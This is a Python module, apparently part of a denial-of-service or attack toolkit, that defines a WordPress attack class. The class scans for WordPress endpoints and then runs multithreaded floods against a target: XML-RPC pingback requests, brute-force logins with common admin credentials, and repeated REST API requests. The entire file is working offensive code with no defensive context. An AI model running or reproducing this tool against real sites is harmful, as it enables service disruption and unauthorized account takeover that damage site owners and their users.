# methods/wordpress_attack.py
import requests
import random
import threading
import time
from bs4 import BeautifulSoup

class WordPressAttack:
    def __init__(self, target, duration, threads):
        self.target = target.rstrip('/')
        self.duration = duration
        self.threads = threads
        self.running = False
        self.endpoints = self.scan_endpoints()
        
    def scan_endpoints(self):
        """Scan for common WordPress endpoints"""
        common_endpoints = [
            '/wp-login.php',
            '/wp-admin/',
            '/xmlrpc.php',
            '/wp-json/wp/v2/users',
            '/wp-content/uploads/',
            '/wp-includes/',
            '/feed/',
            '/comments/feed/'
        ]
        
        found = []
        for endpoint in common_endpoints:
            try:
                url = f"{self.target}{endpoint}"
                response = requests.get(url, timeout=3, headers={'User-Agent': 'Mozilla/5.0'})
                if response.status_code < 400:
                    found.append(endpoint)
            except:
                pass
        
        return found if found else ['/wp-login.php', '/xmlrpc.php']
    
    def xmlrpc_attack(self):
        """XML-RPC pingback attack"""
        xml_payload = """<?xml version="1.0" encoding="iso-8859-1"?>
<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param><value><string>{target}</string></value></param>
<param><value><string>{target}</string></value></param>
</params>
</methodCall>"""
        
        headers = {
            'Content-Type': 'text/xml',
            'User-Agent': 'Mozilla/5.0'
        }
        
        while self.running:
            try:
                payload = xml_payload.format(target=self.target)
                response = requests.post(
                    f"{self.target}/xmlrpc.php",
                    data=payload,
                    headers=headers,
                    timeout=5
                )
                time.sleep(0.1)
            except:
                time.sleep(0.5)
    
    def login_bruteforce(self):
        """WordPress login brute force"""
        common_usernames = ['admin', 'administrator', 'wordpress', 'wpadmin']
        common_passwords = ['admin', 'password', '123456', 'wordpress', 'admin123']
        
        while self.running:
            try:
                username = random.choice(common_usernames)
                password = random.choice(common_passwords)
                
                session = requests.Session()
                login_url = f"{self.target}/wp-login.php"
                
                # Get login page first
                session.get(login_url, timeout=3)
                
                # Prepare login data
                login_data = {
                    'log': username,
                    'pwd': password,
                    'wp-submit': 'Log In',
                    'redirect_to': f"{self.target}/wp-admin/",
                    'testcookie': '1'
                }
                
                # Send login request
                response = session.post(
                    login_url,
                    data=login_data,
                    headers={'User-Agent': 'Mozilla/5.0'},
                    timeout=5,
                    allow_redirects=False
                )
                
                time.sleep(0.2)
            except:
                time.sleep(0.5)
    
    def api_attack(self):
        """WP REST API attack"""
        endpoints = [
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/users',
            '/wp-json/wp/v2/comments',
            '/wp-json/wp/v2/pages'
        ]
        
        while self.running:
            try:
                endpoint = random.choice(endpoints)
                url = f"{self.target}{endpoint}"
                
                # Flood with various HTTP methods
                if random.choice([True, False]):
                    response = requests.get(url, timeout=3)
                else:
                    response = requests.post(url, data={'data': random.randint(1, 9999)}, timeout=3)
                
                time.sleep(0.1)
            except:
                time.sleep(0.5)
    
    def start(self):
        self.running = True
        threads = []
        
        # Start XML-RPC attacks
        for _ in range(self.threads // 3):
            t = threading.Thread(target=self.xmlrpc_attack)
            t.daemon = True
            threads.append(t)
            t.start()
        
        # Start login attacks
        for _ in range(self.threads // 3):
            t = threading.Thread(target=self.login_bruteforce)
            t.daemon = True
            threads.append(t)
            t.start()
        
        # Start API attacks
        for _ in range(self.threads // 3):
            t = threading.Thread(target=self.api_attack)
            t.daemon = True
            threads.append(t)
            t.start()
        
        time.sleep(self.duration)
        self.running = False
        
        for t in threads:
            t.join(timeout=2)